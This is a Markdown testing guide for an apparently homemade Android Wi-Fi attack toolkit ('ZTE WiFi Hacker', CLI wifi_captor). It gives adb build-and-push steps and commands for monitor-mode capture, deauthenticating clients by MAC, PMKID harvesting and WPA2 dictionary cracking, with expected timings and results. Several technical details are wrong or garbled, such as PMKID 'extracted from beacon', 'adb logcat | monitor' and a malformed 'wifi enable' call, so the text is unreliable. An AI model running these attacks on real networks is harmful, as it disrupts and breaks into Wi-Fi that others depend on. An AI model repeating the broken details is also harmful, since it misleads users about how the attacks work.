# ZTE WiFi Hacker - Testing Guide

## Setup

### 1. Native Library Build

```bash
cd wifi_native
make
# Output: libwifi_native.so

# Copy to device
adb push libwifi_native.so /data/local/
adb shell chmod 755 /data/local/libwifi_native.so
```

### 2. CLI Tool Build

```bash
cd wifi_captor
make
# Output: wifi_captor

# Copy to device
adb push wifi_captor /data/local/
adb shell chmod 755 /data/local/wifi_captor
```

### 3. Android App Build

```bash
cd wifi_hacker
./gradlew assembleDebug
# Output: app-debug.apk

adb install app-debug.apk
```

## Basic Tests

### Test 1: Monitor Mode

```bash
# Enable root
adb shell tsu

# Start monitor
wifi_captor start

# Check interface
adb shell ip link show radiotap0
```

Expected output:
```
3: radiotap0: <BROADCAST,MULTICAST,PROMISC,UP,RUNNING,MASTER> mtu 1500
```

### Test 2: Packet Capture

```bash
# Start capture
wifi_captor start

# In another terminal, connect to a Wi-Fi network
# Wait 5 seconds

# Stop capture
wifi_captor stop

# Check pcap file
tcpdump -r test.pcap -n | head -20
```

### Test 3: Deauth Attack

```bash
# Send deauth
wifi_captor deauth AA:BB:CC:DD:EE:FF

# Verify (client should disconnect)
adb shell wifi_captor pmkid
```

### Test 4: PMKID Discovery

```bash
wifi_captor pmkid

# Expected: List of networks with PMKID
```

### Test 5: Dictionary Attack

```bash
# Make sure you're monitoring
wifi_captor start

# Start attack
wifi_captor crack WPA2 "TestNetwork"

# Test with password list
echo -e "password\n123456\nadmin\n" > test_dict.txt
```

## Advanced Testing

### Test Channel Switching

```bash
# Stay connected to network, switch channel
wifi_captor -c 6 start

# Verify channel
adb shell iw dev wlan0 scan
```

### Test Dual-Mode (STA + P2P)

```bash
# Connect to network
adb shell wifi enable

# Start P2P
wifi_captor start

# Verify both interfaces
adb shell ip link show
# Should show wlan0 (managed) and p2p0 (GO)
```

## Performance Tests

### Capture Throughput

```bash
# Start capture
wifi_captor start

# Measure packet rate
adb shell tcpdump -i radiotap0 -c 1000 -q | wc -l
```

Expected: 500-1000 packets/sec for typical office environment

### Deauth Latency

```bash
time wifi_captor deauth AA:BB:CC:DD:EE:FF
```

Expected: <100ms to send frame

### Memory Usage

```bash
# Check memory before
adb shell dumpsys meminfo com.zte.wifihacker

# Run attack for 60 seconds
wifi_captor crack WPA2 "TestNetwork"

# Check memory after
adb shell dumpsys meminfo com.zte.wifihacker
```

## Known Issues

1. **Channel Hopping**: Android Wi-Fi scanner resets radiotap0 every 2 seconds
   - Solution: Disable Wi-Fi scanner in Developer Options

2. **Dictionary Attack Speed**: Limited by CPU
   - Solution: Use smaller dictionary or increase timeout

3. **P2P Mode**: Requires manual P2P setup
   - Use `wifi_captor start --p2p` flag

## Debugging

### Check Driver Logs

```bash
adb logcat | grep wlan
adb logcat | monitor
```

### Verify Interface

```bash
adb shell ip addr show radiotap0
adb shell iw dev
```

### Test Native Functions

```bash
adb shell
cd /data/local/
./wifi_captor start
./wifi_captor deauth
./wifi_captor pmkid
```

## Expected Results

### Successful Monitor Mode
- radiotap0 interface visible
- Beacon packets captured
- Signal strength reported in dBm

### Successful Deauth
- Client disconnects within 1-2 seconds
- New association attempt visible in pcap

### Successful PMKID
- PMKID extracted from beacon
- 32-byte hex string returned

### Successful Dictionary Attack
- Progress messages shown
- Password found when matched (for known passwords)

## Troubleshooting

### "radiotap0 not found"
- Solution: Ensure WiFi is enabled and not connected to any network

### "Monitor mode failed"
- Solution: Try -c 6 channel, check Country code

### "Native library not found"
- Solution: Verify library path, check permissions

### Slow performance
- Solution: Use -c single channel, reduce timeout
